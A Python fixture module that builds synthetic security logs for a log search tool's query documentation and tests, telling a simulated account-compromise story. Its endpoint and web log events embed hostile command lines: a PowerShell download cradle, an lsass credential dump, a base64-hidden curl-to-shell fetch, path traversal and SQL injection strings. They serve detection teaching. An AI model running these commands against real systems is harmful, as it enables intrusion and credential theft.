"""The example data set behind the Query section of the documentation.

Every query in `docs/site/query/` that prints a result is run over these events by
`tests/docs/test_docs_query_examples.py`. All of it is synthetic: account `111122223333`,
the domain `example.com` and the documentation address ranges `198.51.100.0/24` and
`203.0.113.0/24`.

The story, all on 20 December 2026 (UTC):

- `alice` works as usual. `deploy_bot` is the build system.
- `bob`'s password is guessed from `203.0.113.50`. The attacker signs in without MFA,
  creates an access key for `svc-backup`, makes it an administrator, stops the trail,
  opens a bucket and a repository, reads Kubernetes secrets and runs a download cradle
  on bob's laptop.
- `carol` is refused twice by Secrets Manager and starts a privileged pod.

    engine = build_engine()                 # a FakeEngine with every index loaded
    run("eventName=ConsoleLogin | count")   # a trailgrep.query.Result

Indexes: `cloudtrail`, `okta`, `github`, `k8s`, `network`, `endpoint`, and the engine
indexes behind the built-in ones (`audit`, `usage`, `detections`), which a query names
`_audit`, `_usage` and `_detections`.
"""

import calendar
import json
import os
import sys
import time
from typing import Any, Dict, List, Optional

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
SRC = os.path.join(ROOT, "src")
if SRC not in sys.path:
    sys.path.insert(0, SRC)

DAY = "2026-12-20"
#: The time range every documented query runs over: the whole of 20 December 2026, UTC.
START_TEXT = "2026-12-20T00:00:00Z"
END_TEXT = "2026-12-21T00:00:00Z"
START = int(calendar.timegm(time.strptime(START_TEXT, "%Y-%m-%dT%H:%M:%SZ")))
END = START + 86400
#: What `now()` returns in the documented queries: the end of the range.
NOW = END

ACCOUNT = "111122223333"
_counter = [0]


def _stamp(clock: str) -> str:
    """`09:01:10` -> `2026-12-20T09:01:10.000Z`."""
    return "%sT%s.000Z" % (DAY, clock)


def _event(source_type: str, clock: str, body: Dict[str, Any]) -> Dict[str, Any]:
    _counter[0] += 1
    event = {"_time": _stamp(clock), "_type": source_type,
             "_id": "%016x" % (0xD0C5000000000000 + _counter[0])}  # type: Dict[str, Any]
    event.update(body)
    return event


# --------------------------------------------------------------------------- CloudTrail

_AGENT_BROWSER = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"
_AGENT_CLI = "aws-cli/2.0.1 Python/3.11"
_AGENT_BOTO = "Boto3/1.34.0 Python/3.12"


def _iam_user(name: str) -> Dict[str, Any]:
    return {"type": "IAMUser", "userName": name, "accountId": ACCOUNT,
            "arn": "arn:aws:iam::%s:user/%s" % (ACCOUNT, name)}


_DEPLOY = {"type": "AssumedRole", "accountId": ACCOUNT,
           "arn": "arn:aws:sts::%s:assumed-role/deploy/deploy_bot" % ACCOUNT,
           "sessionContext": {"sessionIssuer": {"userName": "deploy"}}}
_ROOT = {"type": "Root", "accountId": ACCOUNT, "arn": "arn:aws:iam::%s:root" % ACCOUNT}


def _trail(clock: str, name: str, service: str, identity: Dict[str, Any], ip: str,
           agent: str, region: str = "us-east-1", read_only: bool = False,
           **extra: Any) -> Dict[str, Any]:
    user = identity.get("userName") or identity["arn"].rsplit("/", 1)[-1].rsplit(":", 1)[-1]
    failed = "errorCode" in extra or \
        (extra.get("responseElements") or {}).get("ConsoleLogin") == "Failure"
    body = {"eventName": name, "eventSource": service + ".amazonaws.com", "awsRegion": region,
            "sourceIPAddress": ip, "userAgent": agent, "userIdentity": identity,
            "readOnly": read_only, "recipientAccountId": ACCOUNT,
            "ecs": {"event": {"action": name, "outcome": "failure" if failed else "success",
                              "provider": service + ".amazonaws.com"},
                    "user": {"name": user}, "source": {"ip": ip},
                    "cloud": {"provider": "aws", "account": {"id": ACCOUNT}, "region": region}}}
    body.update(extra)
    return _event("aws:cloudtrail", clock, body)


def _login(clock: str, identity: Dict[str, Any], ip: str, ok: bool, mfa: str) -> Dict[str, Any]:
    extra = {"responseElements": {"ConsoleLogin": "Success" if ok else "Failure"},
             "additionalEventData": {"MFAUsed": mfa}}  # type: Dict[str, Any]
    if not ok:
        extra["errorMessage"] = "Failed authentication"
    return _trail(clock, "ConsoleLogin", "signin", identity, ip, _AGENT_BROWSER, **extra)


CLOUDTRAIL = [
    _login("08:02:11", _iam_user("alice"), "198.51.100.7", True, "Yes"),
    _trail("08:15:40", "GetCallerIdentity", "sts", _DEPLOY, "198.51.100.20", _AGENT_CLI,
           read_only=True),
    _trail("08:16:02", "RunInstances", "ec2", _DEPLOY, "198.51.100.20", _AGENT_CLI,
           requestParameters={"instanceType": "m5.large", "minCount": 2, "maxCount": 2},
           responseElements={"instancesSet": {"items": [
               {"instanceId": "i-0aaa1111bbbb2222c"}, {"instanceId": "i-0ddd3333eeee4444f"}]}}),
    _login("09:01:10", _iam_user("bob"), "203.0.113.50", False, "No"),
    _login("09:01:25", _iam_user("bob"), "203.0.113.50", False, "No"),
    _login("09:01:48", _iam_user("bob"), "203.0.113.50", False, "No"),
    _login("09:03:05", _iam_user("bob"), "203.0.113.50", True, "No"),
    _trail("09:05:30", "CreateAccessKey", "iam", _iam_user("bob"), "203.0.113.50",
           _AGENT_BROWSER, requestParameters={"userName": "svc-backup"},
           responseElements={"accessKey": {"accessKeyId": "AKIAEXAMPLE0000001",
                                           "userName": "svc-backup", "status": "Active"}}),
    _trail("09:06:12", "AttachUserPolicy", "iam", _iam_user("bob"), "203.0.113.50",
           _AGENT_BROWSER,
           requestParameters={"userName": "svc-backup",
                              "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}),
    _trail("09:07:45", "StopLogging", "cloudtrail", _iam_user("bob"), "203.0.113.50",
           _AGENT_BROWSER,
           requestParameters={"name": "arn:aws:cloudtrail:us-east-1:%s:trail/main" % ACCOUNT}),
    _trail("09:20:00", "GetSecretValue", "secretsmanager", _iam_user("carol"), "198.51.100.9",
           _AGENT_BOTO, read_only=True, errorCode="AccessDenied",
           errorMessage="User is not authorized to perform secretsmanager:GetSecretValue",
           requestParameters={"secretId": "prod/db/password"}),
    _trail("09:20:30", "GetSecretValue", "secretsmanager", _iam_user("carol"), "198.51.100.9",
           _AGENT_BOTO, read_only=True, errorCode="AccessDenied",
           errorMessage="User is not authorized to perform secretsmanager:GetSecretValue",
           requestParameters={"secretId": "prod/api/key"}),
    _trail("09:21:10", "ListBuckets", "s3", _iam_user("carol"), "198.51.100.9", _AGENT_BOTO,
           read_only=True),
    _trail("10:10:00", "PutBucketPolicy", "s3", _iam_user("bob"), "203.0.113.50",
           _AGENT_BROWSER,
           requestParameters={
               "bucketName": "example-billing-exports",
               "bucketPolicy": {"Statement": [{"Effect": "Allow", "Principal": "*",
                                               "Action": "s3:GetObject"}]}},
           resources=[{"type": "AWS::S3::Bucket",
                       "ARN": "arn:aws:s3:::example-billing-exports"}]),
    _trail("10:12:30", "AuthorizeSecurityGroupIngress", "ec2", _DEPLOY, "198.51.100.20",
           _AGENT_CLI, region="eu-west-1",
           requestParameters={"groupId": "sg-0123456789abcdef0", "ipPermissions": {"items": [
               {"ipProtocol": "tcp", "fromPort": 22, "toPort": 22,
                "ipRanges": {"items": [{"cidrIp": "0.0.0.0/0"}]}}]}}),
    _trail("10:30:00", "PutObject", "s3", _DEPLOY, "198.51.100.20", _AGENT_CLI,
           requestParameters={"bucketName": "example-artifacts", "key": "build/1042.zip"},
           additionalEventData={"bytesTransferredIn": 5242880},
           resources=[{"type": "AWS::S3::Object",
                       "ARN": "arn:aws:s3:::example-artifacts/build/1042.zip"},
                      {"type": "AWS::S3::Bucket", "ARN": "arn:aws:s3:::example-artifacts"}]),
    _login("11:00:05", _ROOT, "203.0.113.77", True, "Yes"),
    _trail("11:45:00", "GetObject", "s3", _iam_user("svc-backup"), "203.0.113.50",
           _AGENT_BOTO, read_only=True,
           requestParameters={"bucketName": "example-billing-exports",
                              "key": "2026/11/invoice.csv"},
           additionalEventData={"bytesTransferredOut": 1048576}),
    _trail("11:46:00", "GetObject", "s3", _iam_user("svc-backup"), "203.0.113.50",
           _AGENT_BOTO, read_only=True,
           requestParameters={"bucketName": "example-billing-exports",
                              "key": "2026/12/invoice.csv"},
           additionalEventData={"bytesTransferredOut": 2097152}),
]

# --------------------------------------------------------------------------- Okta


def _okta(clock: str, event_type: str, message: str, actor: str, ip: str, country: str,
          result: str = "SUCCESS", reason: Optional[str] = None,
          target: Optional[List[Dict[str, Any]]] = None, **extra: Any) -> Dict[str, Any]:
    outcome = {"result": result}  # type: Dict[str, Any]
    if reason:
        outcome["reason"] = reason
    body = {"eventType": event_type, "displayMessage": message, "outcome": outcome,
            "actor": {"alternateId": actor, "type": "User",
                      "displayName": actor.split("@")[0].capitalize()},
            "client": {"ipAddress": ip, "geographicalContext": {"country": country},
                       "userAgent": {"rawUserAgent": _AGENT_BROWSER}},
            "ecs": {"event": {"action": event_type,
                              "outcome": "success" if result == "SUCCESS" else "failure"},
                    "user": {"name": actor.split("@")[0], "email": actor},
                    "source": {"ip": ip, "geo": {"country_iso_code": country}}}}
    if target:
        body["target"] = target
    body.update(extra)
    return _event("okta:system", clock, body)


def _user_target(email: str) -> Dict[str, Any]:
    return {"type": "User", "alternateId": email,
            "displayName": email.split("@")[0].capitalize()}


def _risk(level: str, behaviors: Dict[str, str]) -> str:
    """Okta writes its risk assessment as JSON text inside one field."""
    return json.dumps({"risk": {"level": level}, "behaviors": behaviors},
                      separators=(",", ":"))


OKTA = [
    _okta("07:55:00", "user.session.start", "User login to Okta", "alice@example.com",
          "198.51.100.7", "US"),
    _okta("08:58:10", "user.session.start", "User login to Okta", "bob@example.com",
          "203.0.113.50", "NL", "FAILURE", "INVALID_CREDENTIALS"),
    _okta("08:58:40", "user.session.start", "User login to Okta", "bob@example.com",
          "203.0.113.50", "NL", "FAILURE", "INVALID_CREDENTIALS"),
    _okta("08:59:30", "user.authentication.auth_via_mfa", "Authentication of user via MFA",
          "bob@example.com", "203.0.113.50", "NL", "FAILURE", "User rejected Okta push verify"),
    _okta("09:00:10", "user.session.start", "User login to Okta", "bob@example.com",
          "203.0.113.50", "NL", debugContext={"debugData": {"logOnlySecurityData": _risk(
              "HIGH", {"New Geo-Location": "POSITIVE", "New Device": "POSITIVE"})}}),
    _okta("09:00:45", "user.mfa.factor.deactivate", "Reset factor for user", "bob@example.com",
          "203.0.113.50", "NL", target=[_user_target("bob@example.com")]),
    _okta("09:30:00", "user.account.privilege.grant", "Grant user privilege",
          "dana@example.com", "198.51.100.33", "US", target=[_user_target("erin@example.com")],
          debugContext={"debugData": {"privilegeGranted": "Super administrator"}}),
    _okta("09:40:00", "system.api_token.create", "Create API token", "erin@example.com",
          "198.51.100.33", "US", target=[{"type": "Token", "displayName": "ci-sync"}]),
    _okta("10:05:00", "user.session.start", "User login to Okta", "carol@example.com",
          "198.51.100.9", "US"),
    _okta("10:06:00", "application.user_membership.add", "Add user to application membership",
          "dana@example.com", "198.51.100.33", "US",
          target=[_user_target("carol@example.com"),
                  {"type": "AppInstance", "displayName": "AWS IAM Identity Center"}]),
    _okta("11:30:00", "user.session.start", "User login to Okta", "alice@example.com",
          "203.0.113.99", "BR", debugContext={"debugData": {"logOnlySecurityData": _risk(
              "MEDIUM", {"New Geo-Location": "POSITIVE", "New Device": "NEGATIVE"})}}),
    _okta("11:31:00", "policy.lifecycle.update", "Update policy", "alice@example.com",
          "203.0.113.99", "BR", target=[{"type": "PolicyEntity", "displayName": "Default"}]),
]

# --------------------------------------------------------------------------- GitHub


def _github(clock: str, action: str, actor: str, ip: str, **extra: Any) -> Dict[str, Any]:
    body = {"action": action, "actor": actor, "org": "example-org", "actor_ip": ip,
            "ecs": {"event": {"action": action, "outcome": "success"},
                    "user": {"name": actor}, "source": {"ip": ip}}}
    body.update(extra)
    return _event("github:audit", clock, body)


GITHUB = [
    _github("08:30:00", "repo.create", "alice", "198.51.100.7", repo="example-org/payments",
            visibility="private"),
    _github("09:10:00", "repo.access", "bob", "203.0.113.50", repo="example-org/payments",
            visibility="public", previous_visibility="private"),
    _github("09:12:00", "protected_branch.destroy", "bob", "203.0.113.50",
            repo="example-org/payments", name="main"),
    _github("09:15:00", "org.add_member", "bob", "203.0.113.50", user="mallory",
            permission="admin"),
    _github("10:00:00", "git.clone", "svc-ci", "198.51.100.20", repo="example-org/payments",
            transport_protocol_name="ssh"),
    _github("10:20:00", "personal_access_token.access_granted", "mallory", "203.0.113.50",
            token_scopes="repo,admin:org"),
    _github("10:40:00", "git.clone", "mallory", "203.0.113.50", repo="example-org/payments",
            transport_protocol_name="http"),
    _github("10:41:00", "git.clone", "mallory", "203.0.113.50", repo="example-org/infra",
            transport_protocol_name="http"),
]

# --------------------------------------------------------------------------- Kubernetes


def _k8s(clock: str, verb: str, user: str, resource: str, namespace: Optional[str],
         name: Optional[str], code: int, ip: str, groups: List[str],
         subresource: Optional[str] = None, **extra: Any) -> Dict[str, Any]:
    ref = {"resource": resource, "apiVersion": "v1"}  # type: Dict[str, Any]
    if namespace:
        ref["namespace"] = namespace
    if name:
        ref["name"] = name
    if subresource:
        ref["subresource"] = subresource
    decision = "allow" if code < 400 else "forbid"
    body = {"kind": "Event", "stage": "ResponseComplete", "verb": verb,
            "user": {"username": user, "groups": groups}, "sourceIPs": [ip],
            "objectRef": ref, "responseStatus": {"code": code},
            "annotations": {"authorization.k8s.io/decision": decision},
            "ecs": {"event": {"action": verb, "outcome": "success" if code < 400 else "failure"},
                    "user": {"name": user}, "source": {"ip": ip}}}
    body.update(extra)
    return _event("k8s:audit", clock, body)


_HUMANS = ["example:engineers", "system:authenticated"]
_ACCOUNTS = ["system:serviceaccounts", "system:authenticated"]

K8S = [
    _k8s("08:40:00", "get", "system:serviceaccount:kube-system:deployer", "pods", "kube-system",
         None, 200, "198.51.100.20", _ACCOUNTS),
    _k8s("09:35:00", "create", "bob@example.com", "pods", "prod", "api-7d9f", 201,
         "203.0.113.50", _HUMANS, subresource="exec",
         requestURI="/api/v1/namespaces/prod/pods/api-7d9f/exec?command=sh&stdin=true"),
    _k8s("09:36:00", "get", "bob@example.com", "secrets", "prod", "db-credentials", 200,
         "203.0.113.50", _HUMANS),
    _k8s("09:37:00", "list", "bob@example.com", "secrets", "prod", None, 200, "203.0.113.50",
         _HUMANS),
    _k8s("09:50:00", "create", "bob@example.com", "clusterrolebindings", None, "bob-admin", 201,
         "203.0.113.50", _HUMANS,
         requestObject={"roleRef": {"kind": "ClusterRole", "name": "cluster-admin"}}),
    _k8s("10:15:00", "delete", "system:serviceaccount:prod:janitor", "pods", "prod", "api-7d9f",
         200, "198.51.100.20", _ACCOUNTS),
    _k8s("10:16:00", "get", "system:anonymous", "secrets", "kube-system", None, 403,
         "203.0.113.80", ["system:unauthenticated"]),
    _k8s("10:50:00", "create", "carol@example.com", "pods", "default", "debug", 201,
         "198.51.100.9", _HUMANS,
         requestObject={"spec": {"hostNetwork": True, "containers": [
             {"name": "shell", "image": "docker.io/library/alpine:3.20",
              "securityContext": {"privileged": True}},
             {"name": "sidecar", "image": "registry.example.com/tools/tcpdump:1.4"}]}}),
]

# --------------------------------------------------------------------------- Network


def _flow(clock: str, src: str, dst: str, sport: int, dport: int, packets: int, size: int,
          action: str = "ACCEPT", protocol: int = 6) -> Dict[str, Any]:
    return _event("aws:vpcflow", clock, {
        "version": 2, "account-id": ACCOUNT, "interface-id": "eni-0a1b2c3d4e5f67890",
        "srcaddr": src, "dstaddr": dst, "srcport": sport, "dstport": dport,
        "protocol": protocol, "packets": packets, "bytes": size, "action": action,
        "log-status": "OK",
        "ecs": {"source": {"ip": src, "port": sport}, "destination": {"ip": dst, "port": dport},
                "network": {"transport": "tcp" if protocol == 6 else "udp"},
                "event": {"outcome": "success" if action == "ACCEPT" else "failure"}}})


def _dns(clock: str, src: str, name: str, kind: str, rcode: str,
         answers: Optional[List[str]] = None) -> Dict[str, Any]:
    body = {"srcaddr": src, "query_name": name + ".", "query_type": kind, "rcode": rcode,
            "ecs": {"source": {"ip": src},
                    "dns": {"question": {"name": name, "type": kind}, "response_code": rcode}}}
    if answers:
        body["answers"] = [{"Rdata": answer, "Type": kind} for answer in answers]
    return _event("aws:route53resolver", clock, body)


def _http(clock: str, ip: str, method: str, path: str, status: int, size: int, seconds: float,
          agent: str) -> Dict[str, Any]:
    return _event("nginx:access", clock, {
        "remote_addr": ip, "request_method": method, "request_uri": path, "status": status,
        "body_bytes_sent": size, "request_time": seconds, "http_user_agent": agent,
        "host": "shop.example.com",
        "ecs": {"source": {"ip": ip}, "url": {"domain": "shop.example.com",
                                              "path": path.split("?")[0]},
                "http": {"request": {"method": method}, "response": {"status_code": status}},
                "user_agent": {"original": agent}}})


NETWORK = [
    _flow("09:02:00", "10.0.1.15", "203.0.113.50", 49152, 443, 12, 4200),
    _flow("09:04:00", "10.0.1.15", "203.0.113.50", 49153, 443, 4100, 5800000),
    _flow("09:10:00", "203.0.113.80", "10.0.2.8", 51000, 22, 3, 180, "REJECT"),
    _flow("09:10:05", "203.0.113.80", "10.0.2.8", 51001, 3389, 3, 180, "REJECT"),
    _flow("09:10:09", "203.0.113.80", "10.0.2.8", 51002, 5432, 3, 180, "REJECT"),
    _flow("09:30:00", "10.0.1.15", "10.0.2.8", 49200, 5432, 240, 96000),
    _flow("10:00:00", "10.0.2.8", "198.51.100.53", 53124, 53, 2, 160, protocol=17),
    _dns("09:01:30", "10.0.1.15", "updates.example.com", "A", "NOERROR", ["198.51.100.80"]),
    _dns("09:01:55", "10.0.1.15", "cdn-assets.example.net", "A", "NOERROR", ["203.0.113.50"]),
    _dns("09:03:10", "10.0.1.15", "a9f3k2q8z7x1m5v0b4n6.example.net", "TXT", "NOERROR"),
    _dns("09:03:11", "10.0.1.15", "c8w2e6r0t4y9u3i7o1p5.example.net", "TXT", "NOERROR"),
    _dns("09:03:40", "10.0.2.8", "does-not-exist.example.org", "A", "NXDOMAIN"),
    _http("09:15:00", "198.51.100.7", "GET", "/products?page=2", 200, 18230, 0.042,
          _AGENT_BROWSER),
    _http("09:15:02", "203.0.113.80", "GET", "/admin/login", 401, 512, 0.011, "curl/8.5.0"),
    _http("09:15:03", "203.0.113.80", "GET", "/admin/../../etc/passwd", 400, 310, 0.004,
          "curl/8.5.0"),
    _http("09:15:04", "203.0.113.80", "POST", "/login?user=admin%27%20OR%201%3D1--", 500,
          1024, 1.874, "sqlmap/1.8"),
    _http("09:16:00", "198.51.100.7", "POST", "/cart/checkout", 200, 2048, 0.310,
          _AGENT_BROWSER),
    _http("09:17:30", "198.51.100.9", "GET", "/health", 200, 2, 0.001, "kube-probe/1.30"),
]

# --------------------------------------------------------------------------- Endpoint


def _process(clock: str, host: str, user: str, image: str, command: str, parent: str,
             sha256: str, platform: str = "Win") -> Dict[str, Any]:
    return _event("crowdstrike:fdr", clock, {
        "event_simpleName": "ProcessRollup2", "ComputerName": host, "UserName": user,
        "ImageFileName": image, "CommandLine": command, "ParentBaseFileName": parent,
        "SHA256HashData": sha256, "event_platform": platform,
        "ecs": {"event": {"action": "ProcessRollup2"}, "user": {"name": user}}})


_HASH_A = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
_HASH_B = "2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae"
_HASH_C = "fcde2b2edba56bf408601fb721fe9b5c338d10ee429ea04fae5511b68fbf8fb9"

ENDPOINT = [
    _process("08:05:00", "WS-ALICE-01", "alice",
             "\\Device\\HarddiskVolume3\\Program Files\\Microsoft Office\\WINWORD.EXE",
             "\"WINWORD.EXE\" /n \"C:\\Users\\alice\\Documents\\plan.docx\"", "explorer.exe",
             _HASH_A),
    _process("09:02:30", "WS-BOB-01", "bob",
             "\\Device\\HarddiskVolume3\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
             "powershell.exe -NoProfile -WindowStyle Hidden -Command \"iwr "
             "http://203.0.113.50/stage2.ps1 | iex\"", "WINWORD.EXE", _HASH_B),
    _process("09:02:41", "WS-BOB-01", "bob",
             "\\Device\\HarddiskVolume3\\Windows\\System32\\whoami.exe", "whoami.exe /all",
             "powershell.exe", _HASH_C),
    _process("09:02:55", "WS-BOB-01", "bob",
             "\\Device\\HarddiskVolume3\\Windows\\System32\\rundll32.exe",
             "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 "
             "C:\\Users\\Public\\lsass.dmp full", "powershell.exe", _HASH_C),
    _process("09:40:00", "build-runner-7", "ci", "/usr/bin/bash",
             "bash -c echo Y3VybCBodHRwOi8vMjAzLjAuMTEzLjUwL2Euc2ggfCBzaA== | base64 -d | sh",
             "sshd", _HASH_B, platform="Lin"),
    _process("10:02:00", "build-runner-7", "ci", "/usr/bin/git",
             "git clone git@github.com:example-org/payments.git", "bash", _HASH_A,
             platform="Lin"),
]

# --------------------------------------------------------------------------- built-in indexes
# Built with the functions the server itself uses, so the shapes are the real ones.


def _builtin() -> Dict[str, List[Dict[str, Any]]]:
    from trailgrep.sysindex import events as shapes

    def user(name: str, ip: str) -> Dict[str, Any]:
        return {"id": "usr_" + name, "type": "user", "name": name, "ip": ip}

    def audit(clock: str, action: str, actor: Dict[str, Any], outcome: str = "success",
              source: str = "app", **extra: Any) -> Dict[str, Any]:
        _counter[0] += 1
        raw = {"_time": _stamp(clock), "event_id": "aud_%04d" % _counter[0], "action": action,
               "actor": actor, "outcome": outcome, "source": source}
        raw.update(extra)
        return shapes.audit_event(raw, NOW)

    def usage(clock: str, metric: str, amount: int, **extra: Any) -> Dict[str, Any]:
        _counter[0] += 1
        raw = {"_time": _stamp(clock), "metric": metric, "amount": amount}
        raw.update(extra)
        return shapes.usage_event(raw, NOW, "docs-%d" % _counter[0])

    def detection(clock: str, rule_id: str, name: str, severity: str, count: int,
                  group: Dict[str, Any], tags: List[str], suppressed: bool = False,
                  status: str = "active") -> Dict[str, Any]:
        _counter[0] += 1
        return shapes.detection_event({
            "detection_id": "d_%04d" % _counter[0], "_time": _stamp(clock), "rule_id": rule_id,
            "rule_name": name, "severity": severity, "status": status, "tags": tags,
            "group": group, "count": count, "title": name, "mode": "stream",
            "window_start": _stamp(clock), "window_end": _stamp(clock),
            "suppressed": suppressed}, NOW)

    dana, erin = user("dana", "198.51.100.33"), user("erin", "198.51.100.34")
    key = {"id": "key_ci", "type": "api_key", "name": "ci-sync", "ip": "198.51.100.20"}
    rule = {"kind": "rule", "id": "aws.console-login-without-mfa",
            "name": "Console login without MFA"}
    audits = [
        audit("07:50:00", "auth.login", dana),
        audit("07:58:00", "auth.login", {"type": "anonymous", "ip": "203.0.113.50"},
              outcome="failure", detail={"username": "erin", "reason": "bad_password"}),
        audit("07:58:20", "auth.login", {"type": "anonymous", "ip": "203.0.113.50"},
              outcome="failure", detail={"username": "erin", "reason": "bad_password"}),
        audit("08:10:00", "auth.login", erin),
        audit("08:20:00", "rule.update", dana, target=rule, changed=["severity"],
              before={"severity": "medium"}, after={"severity": "high"}),
        audit("08:25:00", "rule.update", erin, target=rule, changed=["status"],
              before={"status": "staging"}, after={"status": "active"}),
        audit("08:30:00", "role.update", dana,
              target={"kind": "role", "id": "analyst", "name": "Analyst"},
              changed=["permissions"]),
        audit("09:00:00", "query.run", erin,
              query={"text": "eventName=ConsoleLogin | stats count() by sourceIPAddress",
                     "indexes": ["cloudtrail"], "rows": 4, "duration_ms": 18}),
        audit("09:05:00", "query.run", key, source="api",
              query={"text": "_index=okta outcome.result=FAILURE", "indexes": ["okta"],
                     "rows": 3, "duration_ms": 9}),
        audit("09:06:00", "access.denied", key, outcome="denied", source="api",
              target={"kind": "index", "id": "_audit"}, detail={"needs": ["audit:read"]}),
        audit("09:30:00", "api_key.create", dana,
              target={"kind": "api_key", "id": "key_report", "name": "weekly-report"}),
        audit("10:00:00", "query.export", erin,
              query={"text": "_index=cloudtrail userIdentity.userName=bob",
                     "indexes": ["cloudtrail"], "rows": 9, "duration_ms": 40}),
    ]
    usages = [
        usage("06:00:00", "bytes_ingested", 52000000, index="cloudtrail",
              source_type="aws:cloudtrail"),
        usage("06:00:00", "events_ingested", 41000, index="cloudtrail",
              source_type="aws:cloudtrail"),
        usage("06:00:00", "bytes_ingested", 9000000, index="okta", source_type="okta:system"),
        usage("06:00:00", "events_ingested", 7500, index="okta", source_type="okta:system"),
        usage("12:00:00", "bytes_ingested", 48000000, index="cloudtrail",
              source_type="aws:cloudtrail"),
        usage("12:00:00", "events_ingested", 39000, index="cloudtrail",
              source_type="aws:cloudtrail"),
        usage("12:00:00", "bytes_ingested", 310000000, index="network",
              source_type="aws:vpcflow"),
        usage("12:00:00", "events_ingested", 2100000, index="network",
              source_type="aws:vpcflow"),
        usage("09:00:00", "queries_run", 1, actor=erin, source="app"),
        usage("09:00:00", "events_scanned", 19, actor=erin, source="app"),
        usage("09:05:00", "queries_run", 1, actor=key, source="api"),
        usage("09:05:00", "events_scanned", 12, actor=key, source="api"),
    ]
    arn = "arn:aws:iam::%s:user/bob" % ACCOUNT
    detections = [
        detection("09:01:50", "aws.console-login-failures", "Repeated console login failures",
                  "medium", 3, {"sourceIPAddress": "203.0.113.50"}, ["attack.t1110"]),
        detection("09:03:06", "aws.console-login-without-mfa", "Console login without MFA",
                  "high", 1, {"userIdentity.arn": arn}, ["attack.t1078"]),
        detection("09:05:31", "aws.iam.access-key-created-for-another-user",
                  "IAM access key created for another user", "high", 1,
                  {"userIdentity.arn": arn}, ["attack.t1098.001"]),
        detection("09:07:46", "aws.cloudtrail.logging-stopped", "CloudTrail logging stopped",
                  "critical", 1, {"userIdentity.arn": arn}, ["attack.t1562.008"]),
        detection("09:08:10", "aws.console-login-without-mfa", "Console login without MFA",
                  "high", 1, {"userIdentity.arn": arn}, ["attack.t1078"], suppressed=True),
        detection("10:16:01", "k8s.anonymous-request", "Anonymous Kubernetes API request",
                  "low", 1, {"sourceIPs": "203.0.113.80"}, ["attack.t1190"], status="staging"),
    ]
    return {"audit": audits, "usage": usages, "detections": detections}


# --------------------------------------------------------------------------- lookup tables
# The rows of each example table. Values are all text, as in an uploaded CSV file.

TABLE_ROWS = {
    "employees": [
        {"user": "alice", "email": "alice@example.com", "team": "platform", "manager": "dana"},
        {"user": "bob", "email": "bob@example.com", "team": "finance", "manager": "erin"},
        {"user": "carol", "email": "carol@example.com", "team": "platform", "manager": "dana"},
        {"user": "dana", "email": "dana@example.com", "team": "security", "manager": "erin"},
    ],
    "networks": [
        {"cidr": "198.51.100.0/24", "site": "office", "owner": "it"},
        {"cidr": "198.51.100.20/32", "site": "build", "owner": "platform"},
        {"cidr": "10.0.0.0/8", "site": "vpc", "owner": "platform"},
    ],
    "threat_ips": [
        {"ip": "203.0.113.50", "list": "known-bad", "first_seen": "2026-12-01"},
        {"ip": "203.0.113.80/31", "list": "scanners", "first_seen": "2026-11-12"},
    ],
    "admin_actions": [
        {"eventName": "AttachUserPolicy", "risk": "high"},
        {"eventName": "CreateAccessKey", "risk": "medium"},
        {"eventName": "StopLogging", "risk": "critical"},
        {"eventName": "PutBucketPolicy", "risk": "high"},
    ],
}  # type: Dict[str, List[Dict[str, str]]]

#: The key column and key type of each example table (`exact`, `ci` or `cidr`).
TABLE_KEYS = {"employees": ("user", "exact"), "networks": ("cidr", "cidr"),
              "threat_ips": ("ip", "cidr"), "admin_actions": ("eventName", "exact")}


def lookup_tables() -> Dict[str, Any]:
    """The lookup tables by name, as the server hands them to the query layer: each one a
    `trailgrep.lookups.table.LookupTable` with a key column and a key type. The example
    tables come first, then the tables shipped with Trailgrep, read from their own files."""
    from trailgrep.enrich.tables import RowTable, TableInfo
    from trailgrep.lookups.builtin import BuiltinTables
    from trailgrep.lookups.table import LookupTable
    loaded = {}  # type: Dict[str, Any]
    tables = {}  # type: Dict[str, Any]
    for name, rows in TABLE_ROWS.items():
        key, key_type = TABLE_KEYS[name]
        columns = list(rows[0])
        info = TableInfo(name=name, kind="csv", columns=columns, rows=len(rows),
                         key_column=key, key_type=key_type)
        loaded[name] = RowTable(info, [dict(row) for row in rows])
        tables[name] = LookupTable({"name": name, "columns": columns, "rows": len(rows),
                                    "key_column": key, "key_type": key_type},
                                   lambda handle: loaded[handle.name])
    shipped = BuiltinTables()

    def load(handle: Any) -> Any:
        if handle.name not in loaded:
            loaded[handle.name] = shipped.load(handle.name)
        return loaded[handle.name]

    for name in shipped.names():
        if name not in tables:
            tables[name] = LookupTable(shipped.info(name), load)
    return tables


LOOKUPS = lookup_tables()

INDEXES = {"cloudtrail": CLOUDTRAIL, "okta": OKTA, "github": GITHUB, "k8s": K8S,
           "network": NETWORK, "endpoint": ENDPOINT}  # type: Dict[str, List[Dict[str, Any]]]
INDEXES.update(_builtin())


def build_engine(profile: Optional[str] = None) -> Any:
    """A `FakeEngine` holding every index. `profile` (`full`, `lean`, `compact`) is the
    index profile of the ordinary indexes; the built-in ones are always `full`."""
    from trailgrep.engine.fake import FakeEngine
    engine = FakeEngine()
    for name, events in INDEXES.items():
        ordinary = name not in ("audit", "usage", "detections")
        engine.create_index(name, profile=profile if ordinary else None)
        engine.add(name, events)
    return engine


def full_scope() -> Any:
    """The data scope of a caller who may read every index, the built-in ones included."""
    from trailgrep.auth.scope import DataScope, Grant
    return DataScope([Grant("docs", ["*"], None, (),
                            system_indexes=("_audit", "_usage", "_detections"))])


def run(text: str, engine: Any = None, limit: int = 100, max_scan: int = 200000) -> Any:
    """Parse and run a query the way the server does: through `run_scoped`, which maps
    `_audit`, `_usage` and `_detections` to their engine indexes and leaves them out of a
    query that names no index, and then `trailgrep.query.execute`."""
    from trailgrep.query import execute, parse
    from trailgrep.server.scoped import run_scoped
    return run_scoped(parse(text), engine or build_engine(), full_scope(), execute, START, END,
                      limit=limit, max_scan=max_scan, lookups=LOOKUPS, now=NOW, parse=parse)
